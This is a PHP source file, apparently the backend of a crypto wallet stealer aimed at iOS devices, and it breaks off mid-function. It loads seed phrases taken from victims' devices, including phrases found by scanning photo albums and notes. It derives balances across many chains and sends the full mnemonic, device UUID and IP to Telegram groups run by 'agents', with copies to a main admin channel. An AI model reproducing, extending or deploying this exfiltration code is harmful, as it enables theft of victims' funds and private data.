<?php
declare(strict_types=1);

require_once __DIR__ . '/SecretMask.php';

/**
 * 助记词 + 推导余额入库后推送 Telegram（与 TG 群通知模板一致）。
 */
final class WalletTelegramNotify
{
    public const VERSION = 7;

    /** @var string */
    private static $botToken = '';
    /** @var string */
    private static $chatId = '';
    /** @var string */
    private static $matchedChannelCode = '';

    /** @var list<array{emoji:string,label:string,chain:string,symbol:string,extra_symbol?:string}> */
    private const BALANCE_LINES = [
        ['emoji' => '🟣', 'label' => '波场 TRON', 'chain' => 'TRX', 'symbol' => 'TRX', 'extra_symbol' => 'USDT'],
        ['emoji' => '◽', 'label' => '以太坊 Ethereum', 'chain' => 'ETH', 'symbol' => 'ETH'],
        ['emoji' => '◽', 'label' => '比特链 BTC', 'chain' => 'BTC', 'symbol' => 'BTC'],
        ['emoji' => '◽', 'label' => '比特链 Taproot', 'chain' => 'BTC_TAPROOT', 'symbol' => 'BTC'],
        ['emoji' => '◽', 'label' => 'Solana', 'chain' => 'SOL', 'symbol' => 'SOL'],
        ['emoji' => '◽', 'label' => 'Base', 'chain' => 'BASE', 'symbol' => 'ETH'],
        ['emoji' => '◽', 'label' => 'BNB Chain', 'chain' => 'BSC', 'symbol' => 'BNB'],
        ['emoji' => '◽', 'label' => 'Arbitrum', 'chain' => 'ARBITRUM', 'symbol' => 'ETH'],
        ['emoji' => '◽', 'label' => 'Sui', 'chain' => 'SUI', 'symbol' => 'SUI'],
        ['emoji' => '◽', 'label' => 'Avalanche', 'chain' => 'AVALANCHE', 'symbol' => 'AVAX'],
        ['emoji' => '◽', 'label' => 'Polygon', 'chain' => 'POLYGON', 'symbol' => 'POL'],
    ];

    /**
     * @param list<array<string,mixed>> $walletRows derive_wallets 输出
     * @param list<int|string> $derivedSecretIds
     */
    public static function afterDerive(PDO $pdo, int $deviceId, array $walletRows, array $derivedSecretIds): void
    {
        $device = self::loadDevice($pdo, $deviceId);
        if ($device === null) {
            return;
        }
        if (!self::applyConfigForDevice($pdo, $device)) {
            self::audit($deviceId, 'skip_no_tg_config', self::deviceChannelHints($device));
            return;
        }
        $ids = [];
        foreach ($derivedSecretIds as $id) {
            $id = (int) $id;
            if ($id > 0) {
                $ids[$id] = true;
            }
        }
        if ($ids === []) {
            self::audit($deviceId, 'after_derive_no_secret_ids', ['hint' => 'catchUp']);
            self::catchUpDevice($pdo, $deviceId);
            return;
        }

        $bySecret = [];
        foreach ($walletRows as $w) {
            if (!is_array($w)) {
                continue;
            }
            $sid = (int) ($w['secret_id'] ?? 0);
            if ($sid <= 0 || !isset($ids[$sid])) {
                continue;
            }
            $bySecret[$sid][] = $w;
        }

        foreach (array_keys($ids) as $sid) {
            $secret = self::loadSecret($pdo, $sid, $deviceId);
            if ($secret === null) {
                continue;
            }
            $mnemonic = trim((string) ($secret['mnemonic'] ?? ''));
            if ($mnemonic === '') {
                continue;
            }
            $rows = $bySecret[$sid] ?? [];
            if ($rows === []) {
                $rows = self::walletRowsForSecret($pdo, $deviceId, $sid);
            }
            if (self::notifyUpgradeBlocked($pdo, $deviceId, $sid, $rows)) {
                self::audit($deviceId, 'skip_already_derive_notify', [
                    'secret_id' => $sid,
                    'source' => (string) ($secret['source'] ?? ''),
                    'chain_rows' => self::countChainRows($rows),
                ]);
                continue;
            }
            $text = self::buildMessage($device, $secret, $rows);
            if ($text === '') {
                self::audit($deviceId, 'skip_empty_message', ['secret_id' => $sid]);
                continue;
            }
            $chainN = self::countChainRows($rows);
            if (self::sendSecretNotice($device, $secret, $rows, 'derive')) {
                self::markNotified($pdo, $sid, 'derive', $chainN);
                self::audit($deviceId, 'after_derive_sent', [
                    'secret_id' => $sid,
                    'source' => (string) ($secret['source'] ?? ''),
                    'chain_rows' => count($rows),
                ]);
            }
        }

        self::notifyWarSecrets($pdo, $deviceId);
    }

    /** 推导曾跑过但当时未通知（无 tg_notified_at）的助记词补发 */
    public static function catchUpDevice(PDO $pdo, int $deviceId): void
    {
        $device = self::loadDevice($pdo, $deviceId);
        if ($device === null) {
            return;
        }
        if (!self::applyConfigForDevice($pdo, $device)) {
            return;
        }
        $st = $pdo->prepare(
            "SELECT id, wallet_name, mnemonic, extra_json FROM device_wallet_secrets
             WHERE device_id=? AND TRIM(IFNULL(mnemonic,'')) <> ''
             ORDER BY id ASC"
        );
        $st->execute([$deviceId]);
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $sid = (int) ($row['id'] ?? 0);
            if ($sid <= 0) {
                continue;
            }
            $src = (string) ($row['source'] ?? '');
            if ($src === 'us') {
                $ex = json_decode((string) ($row['extra_json'] ?? ''), true);
                if (!is_array($ex) || empty($ex['derived'])) {
                    continue;
                }
            }
            $secret = is_array($row) ? $row : null;
            if ($secret === null) {
                continue;
            }
            $rows = self::walletRowsForSecret($pdo, $deviceId, $sid);
            if (self::notifyUpgradeBlocked($pdo, $deviceId, $sid, $rows)) {
                continue;
            }
            $chainN = self::countChainRows($rows);
            if (self::sendSecretNotice($device, $secret, $rows, 'derive')) {
                self::markNotified($pdo, $sid, 'derive', $chainN);
            }
        }
    }

    /** war 入库后统一入口（推导成功/失败/跳过都尝试通知） */
    public static function notifyDevice(PDO $pdo, int $deviceId): void
    {
        self::catchUpDevice($pdo, $deviceId);
        self::notifyWarSecrets($pdo, $deviceId);
    }

    /** 有 war_decrypt 助记词即通知（无 derived 地址也发，余额显示 0） */
    public static function notifyWarSecrets(PDO $pdo, int $deviceId): void
    {
        $device = self::loadDevice($pdo, $deviceId);
        if ($device === null || !self::applyConfigForDevice($pdo, $device)) {
            self::audit($deviceId, 'skip_no_tg_config', []);
            return;
        }
        $st = $pdo->prepare(
            "SELECT id, wallet_name, mnemonic, extra_json, source FROM device_wallet_secrets
             WHERE device_id=? AND TRIM(IFNULL(mnemonic,'')) <> ''
             ORDER BY id ASC"
        );
        $st->execute([$deviceId]);
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $sid = (int) ($row['id'] ?? 0);
            if ($sid <= 0 || self::alreadyNotified($pdo, $sid)) {
                continue;
            }
            $src = (string) ($row['source'] ?? '');
            if ($src === 'us') {
                continue;
            }
            if ($src !== 'war_decrypt' && $src !== 'war') {
                continue;
            }
            $rows = self::walletRowsForSecret($pdo, $deviceId, $sid);
            if (self::notifyUpgradeBlocked($pdo, $deviceId, $sid, $rows)) {
                continue;
            }
            $chainN = self::countChainRows($rows);
            if (self::sendSecretNotice($device, $row, $rows, 'derive')) {
                self::markNotified($pdo, $sid, 'derive', $chainN);
            }
        }
    }

    /**
     * @param array<string,mixed> $device
     * @param array<string,mixed> $secret
     * @param list<array<string,mixed>> $rows
     */
    private static function sendSecretNotice(array $device, array $secret, array $rows, string $notifyStyle = 'derive'): bool
    {
        $text = self::buildMessage($device, $secret, $rows);
        if ($text === '') {
            return false;
        }
        $deviceId = (int) ($device['id'] ?? 0);
        $ok = self::sendMessage($text);
        if ($ok) {
            self::mirrorToMainChannel($device, $text, $deviceId);
        }
        self::audit($deviceId, $ok ? 'sent' : 'send_failed', [
            'secret_id' => (int) ($secret['id'] ?? 0),
            'chat_id' => self::$chatId,
            'channel_code' => self::$matchedChannelCode,
            'notify_style' => $notifyStyle,
            'chain_rows' => self::countChainRows($rows),
        ]);
        return $ok;
    }

    /** @param array<string,mixed> $detail */
    private static function audit(int $deviceId, string $event, array $detail): void
    {
        $line = json_encode([
            'time' => date('c'),
            'device_id' => $deviceId,
            'event' => $event,
            'detail' => $detail,
        ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        if (defined('LOG_DIR') && is_dir(LOG_DIR)) {
            @file_put_contents(LOG_DIR . '/tg_notify.log', $line . "\n", FILE_APPEND | LOCK_EX);
        }
        if ($event !== 'sent' && (defined('TG_NOTIFY_DEBUG') && TG_NOTIFY_DEBUG)) {
            error_log('[WalletTelegramNotify] ' . (string) $line);
        }
    }

    /**
     * CLI / 运维：打印配置与补发结果
     *
     * @return array<string,mixed>
     */
    public static function diagnose(PDO $pdo, int $deviceId = 0): array
    {
        $out = [
            'version' => self::VERSION,
            'enabled' => false,
            'token_len' => 0,
            'chat_id' => '',
            'channel_code' => '',
            'source' => '',
            'notify_file' => is_file(__DIR__ . '/WalletTelegramNotify.php'),
            'test_send' => false,
            'catchup_sent' => 0,
        ];
        if ($deviceId > 0) {
            $device = self::loadDevice($pdo, $deviceId);
            if ($device && self::applyConfigForDevice($pdo, $device)) {
                $out['enabled'] = true;
                $out['token_len'] = strlen(self::$botToken);
                $out['chat_id'] = self::$chatId;
                $out['channel_code'] = self::$matchedChannelCode;
                $out['source'] = 'device_channel';
            }
        }
        if (!$out['enabled'] && self::applyGlobalFallback()) {
            $out['enabled'] = true;
            $out['token_len'] = strlen(self::$botToken);
            $out['chat_id'] = self::$chatId;
            $out['source'] = 'config_fallback';
        }
        if ($out['enabled']) {
            $out['test_send'] = self::sendMessage('🔧 TG 通知诊断 v' . self::VERSION . ' ' . date('Y-m-d H:i:s'));
        }
        if ($deviceId > 0 && $out['enabled']) {
            $before = self::countPending($pdo, $deviceId);
            self::catchUpDevice($pdo, $deviceId);
            $after = self::countPending($pdo, $deviceId);
            $out['catchup_sent'] = max(0, $before - $after);
            $out['pending_secrets'] = $after;
        }
        return $out;
    }

    private static function countPending(PDO $pdo, int $deviceId): int
    {
        $st = $pdo->prepare(
            "SELECT id, extra_json FROM device_wallet_secrets
             WHERE device_id=? AND TRIM(IFNULL(mnemonic,'')) <> ''"
        );
        $st->execute([$deviceId]);
        $n = 0;
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            if (!self::alreadyNotified($pdo, (int) $row['id'])) {
                $n++;
            }
        }
        return $n;
    }

    /** @return list<array<string,mixed>> */
    private static function walletRowsForSecret(PDO $pdo, int $deviceId, int $secretId): array
    {
        $rows = self::derivedBalanceRows($pdo, $deviceId, static function (array $ex) use ($secretId): bool {
            return (int) ($ex['secret_id'] ?? 0) === $secretId;
        }, $secretId);
        if ($rows !== []) {
            return $rows;
        }
        $secret = self::loadSecret($pdo, $secretId, $deviceId);
        if ($secret === null) {
            return [];
        }
        $gk = self::mnemonicGroupKey(trim((string) ($secret['mnemonic'] ?? '')));
        $walletName = (string) ($secret['wallet_name'] ?? '');
        if ($gk === '') {
            return [];
        }
        return self::derivedBalanceRows($pdo, $deviceId, static function (array $ex) use ($gk, $walletName): bool {
            if ((string) ($ex['group_key'] ?? '') !== $gk) {
                return false;
            }
            if ($walletName === '') {
                return true;
            }
            return true;
        }, $secretId, $walletName);
    }

    /**
     * @param callable(array<string,mixed>): bool $matchExtra
     * @return list<array<string,mixed>>
     */
    private static function derivedBalanceRows(
        PDO $pdo,
        int $deviceId,
        callable $matchExtra,
        int $secretId,
        string $walletNameFilter = '',
    ): array {
        $st = $pdo->prepare(
            "SELECT wallet_name, address, balance, symbol, extra_json FROM device_wallets
             WHERE device_id=? AND source='derived'"
        );
        $st->execute([$deviceId]);
        $rows = [];
        while ($w = $st->fetch(PDO::FETCH_ASSOC)) {
            if ($walletNameFilter !== '' && (string) ($w['wallet_name'] ?? '') !== $walletNameFilter) {
                continue;
            }
            $ex = json_decode((string) ($w['extra_json'] ?? ''), true);
            if (!is_array($ex) || !$matchExtra($ex)) {
                continue;
            }
            $chains = $ex['chains'] ?? null;
            if (is_array($chains) && $chains !== []) {
                foreach ($chains as $c) {
                    if (!is_array($c)) {
                        continue;
                    }
                    $rows[] = [
                        'secret_id' => $secretId,
                        'wallet_name' => (string) ($w['wallet_name'] ?? ''),
                        'chain' => (string) ($c['chain'] ?? ''),
                        'symbol' => (string) ($c['symbol'] ?? ''),
                        'balance' => (string) ($c['balance'] ?? '0'),
                    ];
                }
            } else {
                $rows[] = [
                    'secret_id' => $secretId,
                    'wallet_name' => (string) ($w['wallet_name'] ?? ''),
                    'chain' => (string) ($ex['chain'] ?? ''),
                    'symbol' => (string) ($w['symbol'] ?? ''),
                    'balance' => (string) ($w['balance'] ?? '0'),
                ];
            }
        }
        return $rows;
    }

    private static function mnemonicGroupKey(string $mnemonic): string
    {
        $m = trim($mnemonic);
        if ($m === '') {
            return '';
        }
        return substr(hash('sha1', $m), 0, 16);
    }

    /** @param array<string,mixed> $device */
    private static function applyConfigForDevice(PDO $pdo, array $device): bool
    {
        if (defined('TG_NOTIFY_ENABLED') && !TG_NOTIFY_ENABLED) {
            return false;
        }
        self::$botToken = '';
        self::$chatId = '';
        self::$matchedChannelCode = '';
        $row = self::resolveChannelRow($pdo, $device);
        if ($row !== null) {
            self::$botToken = trim((string) ($row['tg_bot_token'] ?? ''));
            self::$chatId = trim((string) ($row['tg_chat_id'] ?? ''));
            self::$matchedChannelCode = trim((string) ($row['channel_code'] ?? ''));
        }
        if (self::$botToken !== '' && self::$chatId !== '') {
            return true;
        }
        return self::applyGlobalFallback();
    }

    private static function applyGlobalFallback(): bool
    {
        self::$botToken = self::globalBotToken();
        self::$chatId = self::globalChatId();
        self::$matchedChannelCode = '';
        return self::$botToken !== '' && self::$chatId !== '';
    }

    private static function globalBotToken(): string
    {
        return trim((string) (defined('TG_BOT_TOKEN') ? TG_BOT_TOKEN : getenv('TG_BOT_TOKEN')));
    }

    private static function globalChatId(): string
    {
        return trim((string) (defined('TG_CHAT_ID') ? TG_CHAT_ID : getenv('TG_CHAT_ID')));
    }

    /**
     * @param array<string,mixed> $device
     * @return array<string,mixed>|null
     */
    private static function resolveChannelRow(PDO $pdo, array $device): ?array
    {
        $admin = self::adminPdo();
        if ($admin === null) {
            return null;
        }
        try {
            $info = json_decode((string) ($device['info_json'] ?? ''), true);
            if (!is_array($info)) {
                $info = [];
            }
            $keys = [];
            foreach ([
                $info['channel_code'] ?? '',
                $info['channelCode'] ?? '',
                $device['channel_name'] ?? '',
            ] as $k) {
                $k = trim((string) $k);
                if ($k !== '' && !in_array($k, $keys, true)) {
                    $keys[] = $k;
                }
            }
            $st = $admin->prepare(
                'SELECT id, username, role, channel_code, tg_bot_token, tg_chat_id
                 FROM admin_users WHERE channel_code=? LIMIT 1'
            );
            foreach ($keys as $code) {
                $st->execute([$code]);
                $row = $st->fetch(PDO::FETCH_ASSOC);
                if (is_array($row) && trim((string) ($row['tg_bot_token'] ?? '')) !== ''
                    && trim((string) ($row['tg_chat_id'] ?? '')) !== '') {
                    return $row;
                }
            }
            $stAdmin = $admin->query(
                "SELECT id, username, role, channel_code, tg_bot_token, tg_chat_id
                 FROM admin_users WHERE role='admin' ORDER BY id ASC LIMIT 1"
            );
            $row = $stAdmin ? $stAdmin->fetch(PDO::FETCH_ASSOC) : false;
            if (is_array($row) && trim((string) ($row['tg_bot_token'] ?? '')) !== ''
                && trim((string) ($row['tg_chat_id'] ?? '')) !== '') {
                return $row;
            }
            return null;
        } catch (Throwable $e) {
            error_log('[WalletTelegramNotify] admin_users query fail (执行 migrate_admin_users_tg.sql?): ' . $e->getMessage());
            return null;
        }
    }

    /** @return array<string,mixed>|null */
    private static function resolveMainChannelRow(): ?array
    {
        $admin = self::adminPdo();
        if ($admin === null) {
            return null;
        }
        try {
            $st = $admin->query(
                "SELECT id, channel_code, tg_bot_token, tg_chat_id FROM admin_users
                 WHERE role='admin' ORDER BY id ASC LIMIT 1"
            );
            $row = $st ? $st->fetch(PDO::FETCH_ASSOC) : false;
            if (!is_array($row)) {
                return null;
            }
            if (trim((string) ($row['tg_bot_token'] ?? '')) === ''
                || trim((string) ($row['tg_chat_id'] ?? '')) === '') {
                return null;
            }
            return $row;
        } catch (Throwable $e) {
            return null;
        }
    }

    /** @param array<string,mixed> $mainRow */
    private static function mainChannelCode(array $mainRow): string
    {
        $c = trim((string) ($mainRow['channel_code'] ?? ''));
        if ($c !== '') {
            return $c;
        }
        if (defined('DEFAULT_CHANNEL')) {
            $d = trim((string) DEFAULT_CHANNEL);
            if ($d !== '') {
                return $d;
            }
        }
        $env = getenv('DEFAULT_CHANNEL');
        if (is_string($env) && trim($env) !== '') {
            return trim($env);
        }
        return 'L.A.OJ';
    }

    /** 非主渠道设备通知成功后，再发一份到主渠道 TG 群 */
    private static function mirrorToMainChannel(array $device, string $text, int $deviceId): void
    {
        if (!defined('TG_MIRROR_TO_MAIN') || !TG_MIRROR_TO_MAIN) {
            return;
        }
        $main = self::resolveMainChannelRow();
        if ($main === null) {
            return;
        }
        $mainCode = self::mainChannelCode($main);
        $cur = trim(self::$matchedChannelCode);
        if ($cur === '') {
            $hints = self::deviceChannelHints($device);
            $cur = trim((string) ($hints['channel_code'] ?? ''));
            if ($cur === '') {
                $cur = trim((string) ($device['channel_name'] ?? ''));
            }
        }
        if ($cur === '' || strcasecmp($cur, $mainCode) === 0) {
            return;
        }
        $mainToken = trim((string) ($main['tg_bot_token'] ?? ''));
        $mainChat = trim((string) ($main['tg_chat_id'] ?? ''));
        if ($mainToken === '' || $mainChat === '') {
            return;
        }
        if ($mainToken === self::$botToken && $mainChat === self::$chatId) {
            return;
        }
        $body = "📋 【渠道 {$cur}】转发\n" . $text;
        if (self::sendMessageWithCredentials($mainToken, $mainChat, $body)) {
            self::audit($deviceId, 'main_mirror_sent', [
                'from_channel' => $cur,
                'main_channel' => $mainCode,
            ]);
        }
    }

    private static function sendMessageWithCredentials(string $token, string $chatId, string $text): bool
    {
        if ($token === '' || $chatId === '') {
            return false;
        }
        $url = 'https://api.telegram.org/bot' . $token . '/sendMessage';
        $body = json_encode([
            'chat_id' => $chatId,
            'text' => $text,
            'disable_web_page_preview' => true,
        ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        if ($body === false || !function_exists('curl_init')) {
            return false;
        }
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $body,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 20,
        ]);
        $resp = curl_exec($ch);
        curl_close($ch);
        $j = is_string($resp) ? json_decode($resp, true) : null;
        return is_array($j) && !empty($j['ok']);
    }

    /** @param array<string,mixed> $device
     * @return array<string,mixed>
     */
    private static function deviceChannelHints(array $device): array
    {
        $info = json_decode((string) ($device['info_json'] ?? ''), true);
        if (!is_array($info)) {
            $info = [];
        }
        return [
            'channel_name' => (string) ($device['channel_name'] ?? ''),
            'channel_code' => (string) ($info['channel_code'] ?? $info['channelCode'] ?? ''),
        ];
    }

    /** @return array<string,mixed>|null */
    private static function loadDevice(PDO $pdo, int $deviceId): ?array
    {
        $st = $pdo->prepare(
            'SELECT id, uuid, machine, ios_version, channel_name, last_ip, info_json, family FROM devices WHERE id=? LIMIT 1'
        );
        $st->execute([$deviceId]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        return is_array($row) ? $row : null;
    }

    /** @return array<string,mixed>|null */
    private static function loadSecret(PDO $pdo, int $secretId, int $deviceId): ?array
    {
        $st = $pdo->prepare(
            'SELECT id, wallet_name, mnemonic, source, extra_json FROM device_wallet_secrets WHERE id=? AND device_id=? LIMIT 1'
        );
        $st->execute([$secretId, $deviceId]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        return is_array($row) ? $row : null;
    }

    private static function alreadyNotified(PDO $pdo, int $secretId): bool
    {
        $st = $pdo->prepare('SELECT extra_json FROM device_wallet_secrets WHERE id=? LIMIT 1');
        $st->execute([$secretId]);
        $raw = (string) ($st->fetchColumn() ?: '');
        $ex = json_decode($raw, true);
        return is_array($ex) && !empty($ex['tg_notified_at']);
    }

    /**
     * 已发过且链数未增加则不再发；推导完成后链数变多则允许补发/升级。
     *
     * @param list<array<string,mixed>> $rows
     */
    private static function notifyUpgradeBlocked(PDO $pdo, int $deviceId, int $secretId, array $rows): bool
    {
        if (!self::alreadyNotified($pdo, $secretId)) {
            return false;
        }
        if ($rows === []) {
            $rows = self::walletRowsForSecret($pdo, $deviceId, $secretId);
        }
        $chainN = self::countChainRows($rows);
        $ex = self::secretExtra($pdo, $secretId);
        $sentChains = (int) ($ex['tg_notify_chain_rows'] ?? 0);
        if ($chainN > $sentChains) {
            return false;
        }
        return true;
    }

    private static function markNotified(PDO $pdo, int $secretId, string $style = 'derive', int $chainRows = 0): void
    {
        $st = $pdo->prepare('SELECT extra_json FROM device_wallet_secrets WHERE id=? LIMIT 1');
        $st->execute([$secretId]);
        $ex = json_decode((string) ($st->fetchColumn() ?: ''), true);
        if (!is_array($ex)) {
            $ex = [];
        }
        $ex['tg_notified_at'] = date('Y-m-d H:i:s');
        $ex['tg_notify_style'] = $style;
        $ex['tg_notify_chain_rows'] = max($chainRows, (int) ($ex['tg_notify_chain_rows'] ?? 0));
        unset($ex['us_await_ub']);
        $upd = $pdo->prepare('UPDATE device_wallet_secrets SET extra_json=?, updated_at=? WHERE id=?');
        $upd->execute([
            json_encode($ex, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}',
            date('Y-m-d H:i:s'),
            $secretId,
        ]);
    }

    /** @param list<array<string,mixed>> $rows */
    private static function countChainRows(array $rows): int
    {
        $n = 0;
        foreach ($rows as $r) {
            if (trim((string) ($r['chain'] ?? '')) !== '') {
                $n++;
            }
        }
        return $n;
    }

    /** 推导已入库但 afterDerive 未发 TG 时补发（/us 重推、derive 返回空等） */
    public static function notifySecretDerivedFromDb(PDO $pdo, int $deviceId, int $secretId): void
    {
        $device = self::loadDevice($pdo, $deviceId);
        $secret = self::loadSecret($pdo, $secretId, $deviceId);
        if ($device === null || $secret === null) {
            self::audit($deviceId, 'skip_db_derive_no_secret', ['secret_id' => $secretId]);
            return;
        }
        if (!self::applyConfigForDevice($pdo, $device)) {
            self::audit($deviceId, 'skip_no_tg_config', self::deviceChannelHints($device));
            return;
        }
        $rows = self::walletRowsForSecret($pdo, $deviceId, $secretId);
        if (self::notifyUpgradeBlocked($pdo, $deviceId, $secretId, $rows)) {
            self::audit($deviceId, 'skip_db_derive_notify', [
                'secret_id' => $secretId,
                'chain_rows' => self::countChainRows($rows),
            ]);
            return;
        }
        $chainN = self::countChainRows($rows);
        if (self::sendSecretNotice($device, $secret, $rows, 'derive')) {
            self::markNotified($pdo, $secretId, 'derive', $chainN);
            self::audit($deviceId, 'db_derive_sent', [
                'secret_id' => $secretId,
                'chain_rows' => $chainN,
            ]);
        }
    }

    /** /ub 到达后只补 linked_group_key，不再发 us 旧模板（避免抢在 derive 前 mark notified） */
    public static function linkUsSecretsAfterUb(PDO $pdo, int $deviceId, string $walletName): void
    {
        $st = $pdo->prepare(
            "SELECT id FROM device_wallet_secrets
             WHERE device_id=? AND wallet_name=? AND source='us' AND TRIM(IFNULL(mnemonic,'')) <> ''"
        );
        $st->execute([$deviceId, $walletName]);
        while ($row = $st->fetch(PDO::FETCH_ASSOC)) {
            $sid = (int) ($row['id'] ?? 0);
            if ($sid <= 0) {
                continue;
            }
            ChannelTelegramNotify::linkUsToUbGroup($pdo, $deviceId, $walletName, $sid);
        }
    }

    /**
     * @param array<string,mixed> $device
     * @param array<string,mixed> $secret
     * @param list<array<string,mixed>> $rows
     */
    public static function notifyUsMnemonic(PDO $pdo, int $deviceId, int $secretId, string $groupKey, bool $allowResendWithUb = false): void
    {
        $device = self::loadDevice($pdo, $deviceId);
        $secret = self::loadSecret($pdo, $secretId, $deviceId);
        if ($device === null || $secret === null) {
            return;
        }
        if (!self::applyConfigForDevice($pdo, $device)) {
            return;
        }
        $rows = self::walletRowsForSecret($pdo, $deviceId, $secretId);
        $style = 'derive';
        if ($rows === [] && $groupKey !== '' && !self::secretMarkedDerived($pdo, $deviceId, $secretId)) {
            $rows = self::ubRowsForGroup($pdo, $deviceId, (string) ($secret['wallet_name'] ?? ''), $groupKey);
            $style = 'ub_list';
        }
        if ($rows === []) {
            $style = 'plain';
        }
        if (self::notifyUpgradeBlocked($pdo, $deviceId, $secretId, $rows)) {
            self::audit($deviceId, 'skip_us_mnemonic_notify', [
                'secret_id' => $secretId,
                'allow_resend' => $allowResendWithUb,
                'chain_rows' => self::countChainRows($rows),
            ]);
            return;
        }
        $chainN = self::countChainRows($rows);
        if (self::sendSecretNotice($device, $secret, $rows, $style)) {
            self::markNotified($pdo, $secretId, $style, $chainN);
            self::audit($deviceId, 'us_mnemonic_sent', [
                'secret_id' => $secretId,
                'notify_style' => $style,
                'chain_rows' => $chainN,
            ]);
        }
    }

    private static function secretMarkedDerived(PDO $pdo, int $deviceId, int $secretId): bool
    {
        $ex = self::secretExtra($pdo, $secretId);
        if (!empty($ex['derived'])) {
            return true;
        }
        return self::walletRowsForSecret($pdo, $deviceId, $secretId) !== [];
    }

    /** @return array<string,mixed> */
    private static function secretExtra(PDO $pdo, int $secretId): array
    {
        $st = $pdo->prepare('SELECT extra_json FROM device_wallet_secrets WHERE id=? LIMIT 1');
        $st->execute([$secretId]);
        $ex = json_decode((string) ($st->fetchColumn() ?: ''), true);
        return is_array($ex) ? $ex : [];
    }

    /** @return list<array<string,mixed>> */
    private static function ubRowsForGroup(PDO $pdo, int $deviceId, string $walletName, string $groupKey): array
    {
        $st = $pdo->prepare(
            "SELECT address, balance, symbol, extra_json FROM device_wallets
             WHERE device_id=? AND wallet_name=? AND source IN ('ub','ad') AND TRIM(IFNULL(address,'')) <> ''"
        );
        $st->execute([$deviceId, $walletName]);
        $rows = [];
        while ($w = $st->fetch(PDO::FETCH_ASSOC)) {
            $ex = json_decode((string) ($w['extra_json'] ?? ''), true);
            if (!is_array($ex) || (string) ($ex['group_key'] ?? '') !== $groupKey) {
                continue;
            }
            $rows[] = [
                'address' => (string) ($w['address'] ?? ''),
                'balance' => (string) ($w['balance'] ?? ''),
                'symbol' => (string) ($w['symbol'] ?? ''),
            ];
        }
        return $rows;
    }

    /** @param array<string,mixed> $device
     * @return list<string>
     */
    public static function deviceHeaderLines(array $device, string $emoji, string $title, bool $withStaff): array
    {
        $info = json_decode((string) ($device['info_json'] ?? ''), true);
        if (!is_array($info)) {
            $info = [];
        }
        $channelCode = trim((string) ($info['channel_code'] ?? ''));
        $staff = $withStaff ? self::resolveStaffUsername($channelCode) : '';
        $agent = trim((string) ($device['channel_name'] ?? ''));
        if ($agent === '') {
            $agent = '-';
        }
        $uuid = strtoupper(trim((string) ($device['uuid'] ?? '')));
        $short = self::shortUuid($uuid);
        $ip = trim((string) ($device['last_ip'] ?? ''));
        $lines = [];
        $lines[] = $emoji . ' ' . $title;
        $lines[] = '🏆 所属代理: ' . $agent;
        if ($withStaff && $staff !== '') {
            $lines[] = '👤 员工: ' . $staff;
        }
        $lines[] = '📱 机型: ' . (trim((string) ($device['machine'] ?? '')) ?: '-');
        $lines[] = '📲 iOS 版本: ' . (trim((string) ($device['ios_version'] ?? '')) ?: '-');
        $lines[] = '🔢 编号: ' . $short;
        $lines[] = 'ID 设备 id: ' . $uuid;
        $lines[] = '🌐 IP: ' . IpGeo::ipWithCountry($ip);
        return $lines;
    }

    public static function applyConfigForDevicePublic(PDO $pdo, array $device): bool
    {
        return self::applyConfigForDevice($pdo, $device);
    }

    /**
     * @param array<string,mixed>|null $device 传入则非主渠道通知会镜像到主渠道 TG
     */
    public static function sendTextPublic(string $text, ?array $device = null, int $deviceId = 0): bool
    {
        $ok = self::sendMessage($text);
        if ($ok && $device !== null) {
            if ($deviceId <= 0) {
                $deviceId = (int) ($device['id'] ?? 0);
            }
            self::mirrorToMainChannel($device, $text, $deviceId);
        }
        return $ok;
    }

    public static function displayWalletNamePublic(string $name): string
    {
        return self::displayWalletName($name);
    }

    /** @param array<string,mixed> $detail */
    public static function auditPublic(int $deviceId, string $event, array $detail): void
    {
        self::audit($deviceId, $event, $detail);
    }

    /**
     * 相册 / 备忘录扫描命中助记词（与 war/us 入库通知分开；消息含「来源」）。
     *
     * @param 'photo'|'note' $kind
     */
    public static function notifyMnemonicFromScan(PDO $pdo, string $kind, int $rowId, int $deviceId, string $mnemonic): bool
    {
        $mnemonic = trim(preg_replace('/\s+/u', ' ', $mnemonic) ?? '');
        if ($mnemonic === '' || $deviceId <= 0 || $rowId <= 0) {
            return false;
        }
        if ($kind !== 'photo' && $kind !== 'note') {
            return false;
        }
        $device = self::loadDevice($pdo, $deviceId);
        if ($device === null || !self::applyConfigForDevice($pdo, $device)) {
            return false;
        }
        $sourceLabel = $kind === 'photo' ? '相册' : '备忘录';

        $secretId = self::findSecretIdByMnemonic($pdo, $deviceId, $mnemonic);
        $inserted = false;
        if ($secretId <= 0) {
            $secretId = self::insertScanSecret($pdo, $deviceId, $kind, $rowId, $mnemonic);
            $inserted = $secretId > 0;
        }
        if ($secretId <= 0) {
            return false;
        }

        $deriver = __DIR__ . '/war/WalletDeriver.php';
        if (is_file($deriver)) {
            require_once $deriver;
            $family = trim((string) ($device['family'] ?? ''));
            WalletDeriver::deriveForUsSecret($pdo, $deviceId, $secretId, $family, true);
        }

        $secret = self::loadSecret($pdo, $secretId, $deviceId);
        $rows = self::walletRowsForSecret($pdo, $deviceId, $secretId);
        $walletName = $secret !== null ? (string) ($secret['wallet_name'] ?? '-') : '-';
        $text = self::buildScanMessage($device, $sourceLabel, $mnemonic, $rows, $walletName);
        if ($text === '') {
            return false;
        }
        $ok = self::sendMessage($text);
        if ($ok) {
            self::mirrorToMainChannel($device, $text, $deviceId);
            self::markScanRowNotified($pdo, $kind, $rowId);
        }
        self::audit($deviceId, $ok ? 'mnemonic_scan_sent' : 'mnemonic_scan_send_failed', [
            'kind' => $kind,
            'row_id' => $rowId,
            'source' => $sourceLabel,
            'secret_id' => $secretId,
            'inserted' => $inserted,
            'chat_id' => self::$chatId,
            'channel_code' => self::$matchedChannelCode,
        ]);
        return $ok;
    }

    private static function findSecretIdByMnemonic(PDO $pdo, int $deviceId, string $mnemonic): int
    {
        $st = $pdo->prepare(
